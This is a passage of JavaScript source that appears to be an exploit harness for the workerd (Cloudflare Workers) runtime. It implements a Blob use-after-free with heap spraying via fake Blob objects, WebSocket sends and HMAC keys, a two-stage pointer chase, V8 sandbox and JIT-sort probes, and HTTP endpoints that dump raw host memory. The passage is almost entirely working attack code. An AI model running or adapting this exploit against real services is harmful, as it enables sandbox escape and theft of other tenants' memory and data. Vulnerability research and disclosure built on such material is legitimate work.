      peer.addEventListener("message", onMessage);
      peer.addEventListener("error", onError);
      peer.accept();
    });
    await nextEventLoopTurn();

    const secondPayload = makePayload(
        chasedTarget, secondMarker, options.length);
    let secondIndex = -1;
    let secondSends = 0;
    for (; secondSends < options.spray && secondIndex < 0; ++secondSends) {
      state.spraySocketState.socket.send(secondPayload);
      secondIndex = findMarker(secondMarker);
    }
    if (secondIndex < 0) {
      jsgHostReadKeepAlive.push(state, retainedPayloads, firstBytes);
      return {
        ok: false,
        stage: "jsg-host-pointer-chase",
        reason: "second-freed-slot-not-reclaimed",
        firstIndex,
        firstSends,
        secondSends,
        anchor: "0x" + state.anchor.toString(16),
        metadataTarget: "0x" + state.target.toString(16),
        chasedBase: "0x" + chasedBase.toString(16),
        chaseDelta: options.chaseDelta,
        chasePage: options.chasePage,
        chasedTarget: "0x" + chasedTarget.toString(16),
        firstHex: bytesToHex(firstBytes),
      };
    }

    const secondBytes = new Uint8Array(
        await state.pairs[secondIndex].carrier.arrayBuffer());
    if (secondBytes.byteLength !== options.length) {
      throw new Error("pointer-chase second read length mismatch");
    }
    jsgHostReadKeepAlive.push(
        state, retainedPayloads, firstBytes, secondBytes);
    return {
      ok: true,
      stage: "jsg-host-pointer-chase",
      primitive: "two-stage-Blob-UAF-read",
      anchor: "0x" + state.anchor.toString(16),
      metadataTarget: "0x" + state.target.toString(16),
      chasedBase: "0x" + chasedBase.toString(16),
      chaseDelta: options.chaseDelta,
      chasePage: options.chasePage,
      chasedTarget: "0x" + chasedTarget.toString(16),
      firstIndex,
      secondIndex,
      firstSends,
      secondSends,
      drainedMessages,
      length: options.length,
      firstHex: bytesToHex(firstBytes),
      secondHex: bytesToHex(secondBytes),
    };
  }

  const reclaimMarker = 0x3ff123456789abcdn;
  const allocationSizes = options.scanSizes ?
      Array.from({length: ((0x200 - 0xa0) >>> 3) + 1},
          (_, i) => 0xa0 + i * 8) :
      [options.allocSize];
  const allocations = [];
  const fakeBlobs = [];
  const oracleBits = new DataView(new ArrayBuffer(8));
  const preSprayOracleWords = [];
  for (const pair of state.pairs) {
    oracleBits.setFloat64(0, pair.oracle.highWaterMark, true);
    preSprayOracleWords.push(
        "0x" + oracleBits.getBigUint64(0, true).toString(16));
  }
  const scan = [];
  let chosenAllocSize = 0;
  let oracleWords = [];
  let reclaimedIndices = [];
  for (const allocSize of allocationSizes) {
    const fakeBlob = new Uint8Array(allocSize);
    const fakeBlobView = new DataView(fakeBlob.buffer);
    fakeBlobView.setBigUint64(options.markerOffset, reclaimMarker, true);
    if (options.victimKind === "blob") {
      const objectBaseInPayload = options.markerOffset - 0x68;
      if (objectBaseInPayload < 0 || objectBaseInPayload + 0xa8 > allocSize) {
        throw new Error("markerOffset does not leave room for the fake Blob");
      }
      fakeBlobView.setBigUint64(objectBaseInPayload + 0x90, state.target, true);
      fakeBlobView.setBigUint64(
          objectBaseInPayload + 0x98, BigInt(options.length), true);
    }
    fakeBlobs.push(fakeBlob);
    for (let i = 0; i < options.spray; ++i) {
      if (options.sprayKind === "response") {
        allocations.push(new Response(fakeBlob));
      } else if (options.sprayKind === "websocket") {
        state.spraySocketState.socket.send(fakeBlob);
      } else {
        allocations.push(await crypto.subtle.importKey(
            "raw", fakeBlob, {name: "HMAC", hash: "SHA-256"}, false, ["sign"]));
      }
    }

    oracleWords = [];
    reclaimedIndices = [];
    for (let i = 0; i < state.pairs.length; ++i) {
      const value = state.pairs[i].oracle.highWaterMark;
      oracleBits.setFloat64(0, value, true);
      const word = oracleBits.getBigUint64(0, true);
      oracleWords.push("0x" + word.toString(16));
      if (word === reclaimMarker) reclaimedIndices.push(i);
    }
    scan.push({allocSize, firstOracle: oracleWords[0]});
    if (reclaimedIndices.length === state.pairs.length) {
      chosenAllocSize = allocSize;
      break;
    }
  }

  const retained = {
    carriers: state.pairs.map((pair) => pair.carrier),
    oracles: state.pairs.map((pair) => pair.oracle),
    allocations,
    fakeBlobs,
    pieCarrier: state.pieCarrier,
    pieSource: state.pieSource,
    requestEventText: state.requestEventText,
    requestEvent: state.requestEvent,
    spraySocketState: state.spraySocketState,
  };
  jsgHostReadKeepAlive.push(retained);

  if (options.calibrateOnly) {
    const readerOracleWords = [];
    for (const carrier of retained.carriers) {
      const value = carrier.highWaterMark;
      oracleBits.setFloat64(0, value, true);
      readerOracleWords.push(
          "0x" + oracleBits.getBigUint64(0, true).toString(16));
    }
    return {
      ok: true,
      stage: "jsg-host-allocation-calibration",
      collectedAt,
      pairs: options.pairs,
      sacrifices: options.sacrifices,
      spray: options.spray,
      allocSize: options.allocSize,
      markerOffset: options.markerOffset,
      preSprayOracleWords,
      readerOracleWords,
      oracleWords,
      scan,
    };
  }

  if (options.sizeOnly) {
    return {
      ok: true,
      stage: "jsg-host-reclaimed-size-probe",
      collectedAt,
      preSprayOracleWords,
      oracleWords,
      carrierSizes: retained.carriers.map((carrier) => carrier.size),
      pairs: options.pairs,
      spray: options.spray,
      allocSize: options.allocSize,
    };
  }

  if (options.stop === "sprayed") {
    return {
      ok: true,
      stage: "jsg-blob-uaf-sprayed",
      stopped: "sprayed",
      collectedAt,
      pairs: options.pairs,
      spray: options.spray,
      allocSize: chosenAllocSize || options.allocSize,
      scan,
      anchor: "0x" + state.anchor.toString(16),
      target: "0x" + state.target.toString(16),
    };
  }

  let carrierIndex = reclaimedIndices.length === retained.oracles.length ? 0 : -1;
  if (carrierIndex < 0 && options.pairedHmac) {
    const sawPoison = oracleWords.includes("0xdededededededede");
    const firstMetadata = oracleWords.indexOf("0x0");
    if (sawPoison && firstMetadata >= 0) carrierIndex = firstMetadata;
  }

  if (carrierIndex < 0) {
    return {
      ok: false,
      stage: "jsg-bounded-host-read",
      reason: "freed-blob-slot-not-reclaimed",
      collectedAt,
      oracleWords,
      preSprayOracleWords,
      pairs: options.pairs,
      spray: options.spray,
      allocSize: options.allocSize,
      scan,
      anchor: "0x" + state.anchor.toString(16),
      target: "0x" + state.target.toString(16),
    };
  }

  const readCurrent = async () => options.readMethod === "text" ?
      new TextEncoder().encode(await retained.carriers[carrierIndex].text()) :
      new Uint8Array(await retained.carriers[carrierIndex].arrayBuffer());
  const bytes = await readCurrent();
  if (bytes.byteLength !== options.length) {
    return {
      ok: false,
      stage: "jsg-bounded-host-read",
      reason: "reclaimed-blob-length-mismatch",
      collectedAt,
      observedLength: bytes.byteLength,
      oracleWords,
      pairs: options.pairs,
      spray: options.spray,
      allocSize: options.allocSize,
      chosenAllocSize,
      anchor: "0x" + state.anchor.toString(16),
      target: "0x" + state.target.toString(16),
    };
  }

  let hex = "";
  for (const byte of bytes) hex += byte.toString(16).padStart(2, "0");
  return {
    ok: true,
    stage: "jsg-bounded-host-read",
    primitive: "Blob-UAF-to-WebSocket-reclaim",
    readMethod: options.readMethod,
    anchor: "0x" + state.anchor.toString(16),
    target: "0x" + state.target.toString(16),
    isolateIdentifier: state.isolateIdentifier,
    storedSandboxBase: "0x" + state.storedSandboxBase.toString(16),
    isolateStride: options.isolateStride,
    length: bytes.byteLength,
    carrierIndex,
    reclaimOracle: oracleWords[carrierIndex],
    preSprayOracleWords,
    pairedHmac: options.pairedHmac,
    collectedAt,
    pairs: options.pairs,
    spray: options.spray,
    allocSize: chosenAllocSize,
    scan,
    hex,
  };
}

function boundedQueryInteger(url, name, fallback, minimum, maximum) {
  const text = url.searchParams.get(name);
  if (text === null) return fallback;
  if (!/^[0-9]+$/.test(text)) {
    throw new Error(`${name} must be a decimal integer`);
  }
  const value = Number(text);
  if (!Number.isSafeInteger(value) || value < minimum || value > maximum) {
    throw new Error(`${name} must be in ${minimum}..${maximum}`);
  }
  return value;
}

let cachedResult;
let cachedError;

function encodeDumpBase64(buffer) {
  const bytes = new Uint8Array(buffer);
  const chunkBytes = 0x6000;
  let encoded = "";
  for (let offset = 0; offset < bytes.length; offset += chunkBytes) {
    const chunk = bytes.subarray(offset, offset + chunkBytes);
    encoded += btoa(String.fromCharCode(...chunk));
  }
  return encoded;
}

export default {
  fetch: async function(request, env) {
    const url = new URL(request.url);
    const mode = url.searchParams.get("mode");
    const requiredNonce = url.searchParams.get("deploy");
    if (requiredNonce !== null && requiredNonce !== DEPLOYMENT_NONCE) {
      return Response.json({
        ok: false,
        error: "deployment generation mismatch",
        nonce: DEPLOYMENT_NONCE,
      }, {status: 409});
    }
    if (mode === "version") {
      return Response.json({
        ok: true,
        nonce: DEPLOYMENT_NONCE,
        userAgent: navigator.userAgent,
      });
    }
    if (mode === "ws-copy-smoke") {
      const size = boundedQueryInteger(url, "size", 0xb8, 1, 0x1000);
      const bytes = new Uint8Array(size);
      bytes.fill(0x41);
      if (size >= 0x70) {
        new DataView(bytes.buffer).setBigUint64(
            0x68, 0x3ff123456789abcdn, true);
      }
      const pair = new WebSocketPair();
      pair[0].accept();
      pair[0].send(bytes);
      return Response.json({ok: true, size, pair: pair[1].readyState});
    }
    if (mode === "sort-canary") {
      for (let i = 0; i < 200000; ++i) {
        vulnerableSort([1, 2]);
        vulnerableSort([{}, {}]);
        sortCanaryRaw([i & 0x3fffffff, 0]);
      }
      const target = {};
      const probe = [target, {}];
      vulnerableSort(probe);
      return Response.json({
        ok: true,
        vulnerable: sortCanaryRaw(probe),
        semanticObject: probe[0] === target,
      });
    }
    if (mode === "capabilities") {
      const bindings = [];
      for (const name of Object.keys(env || {}).sort()) {
        const value = env[name];
        const methods = [];
        if (value !== null &&
            (typeof value === "object" || typeof value === "function")) {
          for (const method of ["eval", "newFunction", "newWasmModule"]) {
            if (typeof value[method] === "function") methods.push(method);
          }
        }
        bindings.push({name, type: typeof value, methods});
      }
      let wasmMemory = null;
      try {
        const memory = new WebAssembly.Memory({initial: 1, maximum: 2});
        const initialBytes = memory.buffer.byteLength;
        const previousPages = memory.grow(1);
        wasmMemory = {
          ok: true,
          initialBytes,
          previousPages,
          grownBytes: memory.buffer.byteLength,
        };
      } catch (error) {
        wasmMemory = {
          ok: false,
          error: String(error && error.message ? error.message : error),
        };
      }
      let wasmSharedMemory = null;
      try {
        const memory = new WebAssembly.Memory({
          initial: 1, maximum: 2, shared: true,
        });
        wasmSharedMemory = {
          ok: true,
          initialBytes: memory.buffer.byteLength,
          bufferType: Object.prototype.toString.call(memory.buffer),
        };
      } catch (error) {
        wasmSharedMemory = {
          ok: false,
          error: String(error && error.message ? error.message : error),
        };
      }
      return Response.json({
        ok: true,
        bindings,
        webAssembly: typeof WebAssembly,
        moduleConstructor: typeof WebAssembly.Module,
        compile: typeof WebAssembly.compile,
        wasmMemory,
        wasmSharedMemory,
        weakRef: typeof WeakRef,
        setTimeout: typeof setTimeout,
        schedulerWait: typeof scheduler === "object" && scheduler !== null ?
            typeof scheduler.wait : "undefined",
        arrayBufferTransfer: typeof ArrayBuffer.prototype.transfer,
      });
    }
    if (mode === "unsafe-eval-probe") {
      return import("workerd:unsafe-eval").then((namespace) => {
        const value = namespace.default;
        return Response.json({
          ok: true,
          exported: Object.keys(namespace).sort(),
          methods: ["eval", "newFunction", "newWasmModule"].filter(
              (name) => value && typeof value[name] === "function"),
        });
      }, (error) => Response.json({
        ok: false,
        error: String(error && error.message ? error.message : error),
      }, {status: 403}));
    }
    if (mode !== "auto-dump" && mode !== "auto-dump-forward" &&
        mode !== "auto-dump-b64" && mode !== "auto-dump-forward-b64" &&
        mode !== "dump-info" &&
        mode !== "cage" && mode !== "sandbox" &&
        mode !== "jsg-alias" && mode !== "jsg-native-read" &&
        mode !== "jsg-pie" && mode !== "jsg-host-read" &&
        mode !== "typed-layout" &&
        mode !== "managed-uaf" &&
        mode !== "cross-owner" && mode !== "cross-read" &&
        mode !== "dump-test" &&
        mode !== "native" && mode !== "wasm-native" &&
        mode !== "wasm-absolute" &&
        mode !== "stale" && mode !== "groom-geometry" &&
        mode !== "fake-load" && mode !== "string-map-leak" &&
        mode !== "string-fake-load" &&
        mode !== "string-type-check" && mode !== "string-self-read" &&
        mode !== "map-array-check" && mode !== "map-length-check" &&
        mode !== "map" &&
        mode !== "map-geometry" && mode !== "map-length") {
      if (url.pathname === "/" && mode === null) {
        return new Response("ok", {
          headers: {"Content-Type": "text/plain; charset=utf-8"},
        });
      }
      return new Response("not found", {status: 404});
    }

    if (mode === "cage" || mode === "sandbox" || mode === "native" ||
        mode === "jsg-alias" || mode === "jsg-native-read" ||
        mode === "jsg-pie" || mode === "jsg-host-read" ||
        mode === "typed-layout" ||
        mode === "managed-uaf" ||
        mode === "cross-owner" || mode === "cross-read" ||
        mode === "wasm-native" || mode === "wasm-absolute" ||
        mode === "dump-test" ||
        mode === "stale" || mode === "groom-geometry" ||
        mode === "fake-load" || mode === "string-map-leak" ||
        mode === "string-fake-load" ||
        mode === "string-type-check" || mode === "string-self-read" ||
        mode === "map-array-check" || mode === "map-length-check" ||
        mode === "map" ||
        mode === "map-geometry" || mode === "map-length") {
      try {
        let lastColdError = null;
        for (let tierAttempt = 0; tierAttempt < 4; ++tierAttempt) {
          try {
            let crossOffset = 0n;
            let managedOptions = null;
            let hostReadOptions = null;
            if (mode === "cross-read") {
              const offsetText = url.searchParams.get("offset");
              if (offsetText === null ||
                  !/^(?:0x[0-9a-f]+|[0-9]+)$/i.test(offsetText)) {
                throw new Error("cross-read requires a decimal or hex offset");
              }
              crossOffset = BigInt(offsetText);
              if (crossOffset < 0n || crossOffset >= 0x10000000000n) {
                throw new Error("cross-read offset is outside the V8 sandbox");
              }
            }
            if (mode === "managed-uaf") {
              managedOptions = {
                initialPressureMiB:
                    boundedQueryInteger(url, "initialMiB", 8, 0, 64),
                growPages:
                    boundedQueryInteger(url, "growPages", 256, 1, 1024),
                maxRounds:
                    boundedQueryInteger(url, "rounds", 250, 1, 300),
                perRoundPressureKiB:
                    boundedQueryInteger(url, "pressureKiB", 1024, 0, 2048),
                maximumPages:
                    boundedQueryInteger(url, "maximumPages", 65536,
                                        1024, 65536),
              };
            }
            if (mode === "jsg-host-read") {
              const stop = url.searchParams.get("stop") || "read";
              if (stop !== "pointer" && stop !== "ready" && stop !== "collected" &&
                  stop !== "sprayed" && stop !== "read") {
                throw new Error(
                    "stop must be pointer, ready, collected, sprayed, or read");
              }
              hostReadOptions = {
                stop,
                backPages:
                    boundedQueryInteger(url, "backPages", 0, 0, 65536),
                forwardPages:
                    boundedQueryInteger(url, "forwardPages", 0, 0, 65536),
                fromAnchor:
                    boundedQueryInteger(url, "fromAnchor", 0, 0, 1) === 1,
                within:
                    boundedQueryInteger(url, "within", 0, 0, 4095),
                targetKind: (() => {
                  const kind = url.searchParams.get("targetKind") || "anchor";
                  if (kind !== "anchor" && kind !== "direct" &&
                      kind !== "event" && kind !== "event-neighbor" &&
                      kind !== "stored" && kind !== "stored-neighbor") {
                    throw new Error(
                        "targetKind must be anchor, direct, event, " +
                        "event-neighbor, stored, or stored-neighbor");
                  }
                  return kind;
                })(),
                isolateStride: (() => {
                  const text = url.searchParams.get("isolateStride") || "0";
                  if (!/^-?[0-4]$/.test(text)) {
                    throw new Error("isolateStride must be -4..4");
                  }
                  return Number(text);
                })(),
                directTarget: (() => {
                  const text = url.searchParams.get("directTarget") || "0";
                  if (!/^(?:0x[0-9a-f]+|[0-9]+)$/i.test(text)) {
                    throw new Error("directTarget must be decimal or hex");
                  }
                  const value = BigInt(text);
                  if (value !== 0n &&
                      (value < 0x10000n || value > 0x00007fffffffffffn)) {
                    throw new Error("directTarget is non-canonical");
                  }
                  return value;
                })(),
                expectedAnchor: (() => {
                  const text = url.searchParams.get("expectedAnchor") || "0";
                  if (!/^(?:0x[0-9a-f]+|[0-9]+)$/i.test(text)) {
                    throw new Error("expectedAnchor must be decimal or hex");
                  }
                  const value = BigInt(text);
                  if (value !== 0n &&
                      (value < 0x10000n || value > 0x00007fffffffffffn)) {
                    throw new Error("expectedAnchor is non-canonical");
                  }
                  return value;
                })(),
                length:
                    boundedQueryInteger(url, "length", 32, 1, 65536),
                readMethod: (() => {
                  const method = url.searchParams.get("readMethod") ||
                      "arrayBuffer";
                  if (method !== "arrayBuffer" && method !== "text") {
                    throw new Error("readMethod must be arrayBuffer or text");
                  }
                  return method;
                })(),
                pairs:
                    boundedQueryInteger(url, "pairs", 8, 1, 16),
                sacrifices:
                    boundedQueryInteger(url, "sacrifices", 0, 0, 64),
                spray:
                    boundedQueryInteger(url, "spray", 96, 1, 256),
                allocSize:
                    boundedQueryInteger(url, "allocSize", 0xb8, 0x70, 0x400),
                markerOffset:
                    boundedQueryInteger(url, "markerOffset", 0x70, 0, 0x3f8),
                scanSizes:
                    boundedQueryInteger(url, "scanSizes", 0, 0, 1) === 1,
                pairedHmac:
                    boundedQueryInteger(url, "pairedHmac", 0, 0, 1) === 1,
                chase:
                    boundedQueryInteger(url, "chase", 0, 0, 1) === 1,
                chaseOffset:
                    boundedQueryInteger(url, "chaseOffset", 0, 0, 65528),
                chaseDelta:
                    boundedQueryInteger(
                        url, "chaseDelta", 0, 0, 0x10000000),
                chasePage: (() => {
                  const text = url.searchParams.get("chasePage");
                  if (text === null) return null;
                  if (!/^[0-9]+$/.test(text)) {
                    throw new Error("chasePage must be a decimal integer");
                  }
                  const value = Number(text);
                  if (!Number.isSafeInteger(value) ||
                      value < 0 || value > 65535) {
                    throw new Error("chasePage must be in 0..65535");
                  }
                  return value;
                })(),
                chaseStopAfterFirst:
                    boundedQueryInteger(
                        url, "chaseStopAfterFirst", 0, 0, 1) === 1,
                calibrateOnly:
                    boundedQueryInteger(url, "calibrateOnly", 0, 0, 1) === 1,
                victimKind: (() => {
                  const kind = url.searchParams.get("victimKind") || "blob";
                  if (kind !== "blob" && kind !== "urlsp") {
                    throw new Error("victimKind must be blob or urlsp");
                  }
                  return kind;
                })(),
                sharedVictim:
                    boundedQueryInteger(url, "sharedVictim", 0, 0, 1) === 1,
                sizeOnly:
                    boundedQueryInteger(url, "sizeOnly", 0, 0, 1) === 1,
                sprayKind: (() => {
                  const kind = url.searchParams.get("sprayKind") || "hmac";
                  if (kind === "0") return "hmac";
                  if (kind === "1") return "response";
                  if (kind === "hmac" || kind === "response" ||
                      kind === "websocket") return kind;
                  throw new Error(
                      "sprayKind must be hmac, response, or websocket");
                })(),
                gcRounds:
                    boundedQueryInteger(url, "gcRounds", 48, 1, 128),
                settleRounds:
                    boundedQueryInteger(url, "settleRounds", 8, 0, 32),
                pressureMiB:
                    boundedQueryInteger(url, "pressureMiB", 4, 1, 8),
                gapFill:
                    boundedQueryInteger(url, "gapFill", 0, 0, 2048),
                pressureObjects:
                    boundedQueryInteger(
                        url, "pressureObjects", 0x10000, 0xe000, 0x12000),
              };
            }
            const result = runFlaglessProbe(
                mode, crossOffset, managedOptions || hostReadOptions);
            if (mode === "managed-uaf") {
              const report = await runManagedBackingStoreUaf(
                  result.managedUafState, managedOptions);
              return Response.json(report, {status: report.ok ? 200 : 409});
            }
            if (mode === "jsg-host-read") {
              const report = await runJsgHostRead(
                  result.jsgHostReadState, hostReadOptions);
              return Response.json(report, {status: report.ok ? 200 : 409});
            }
            return Response.json(result.report);
          } catch (error) {
            const message =
                String(error && error.stack ? error.stack : error);
            if (!message.includes("COLD_") || tierAttempt === 3) throw error;
            lastColdError = error;
          }
        }
        throw lastColdError;
      } catch (error) {
        const message =
            String(error && error.stack ? error.stack : error);
        return Response.json({
          ok: false,
          retryable: message.includes("COLD_"),
          error: message,
        }, {status: message.includes("COLD_") ? 425 : 500});
      }
    }

    if (mode === "dump-info") {
      if (cachedResult !== undefined) return Response.json(cachedResult.report);
      if (cachedError !== undefined) {
        return Response.json({ok: false, error: cachedError}, {status: 500});
      }
      return Response.json({ok: false, error: "auto-dump has not run"},
                           {status: 409});
    }

    const backText = url.searchParams.get("back") || "0";
    const back = Number(backText);
    if (!Number.isInteger(back) || back < 0 || back > 0xfffff ||
        String(back) !== backText) {
      return Response.json({
        ok: false,
        error: "back must be an integer from 0 through 1048575",
      }, {status: 400});
    }

    if (cachedResult === undefined && cachedError === undefined) {
      for (let tierAttempt = 0; tierAttempt < 4; ++tierAttempt) {
        try {
          cachedResult = runFlaglessProbe(mode, back);
          break;
        } catch (error) {
          const message =
              String(error && error.stack ? error.stack : error);
          if (message.includes("COLD_") && tierAttempt !== 3) continue;
          cachedError = message;
          break;
        }
      }
    }

    if (cachedError !== undefined) {
      return Response.json({
        ok: false,
        cached: false,
        error: cachedError,
      }, {status: 500});
    }

    if (cachedResult.report.dumpBack !== back) {
      return Response.json({
        ok: false,
        error: "this isolate already dumped another page; redeploy the same " +
            "Worker and request this back value first",
        cachedBack: cachedResult.report.dumpBack,
      }, {status: 409});
    }
    const selectedDump = cachedResult.dump;

    if (mode === "auto-dump-b64" || mode === "auto-dump-forward-b64") {
      return Response.json({
        ok: true,
        report: cachedResult.report,
        encoding: "base64",
        data: encodeDumpBase64(selectedDump.body),
      });
    }

    return new Response(selectedDump.body, {
      headers: {
        "Content-Type": "application/octet-stream",
        "Content-Length": String(selectedDump.length),
        "X-Workerd-Dump-Start": selectedDump.start,
        "X-Workerd-Dump-Length": String(selectedDump.length),
        "X-Workerd-Dump-Mode": "flagless-auto-dump",
      },
    });
  },
};

```
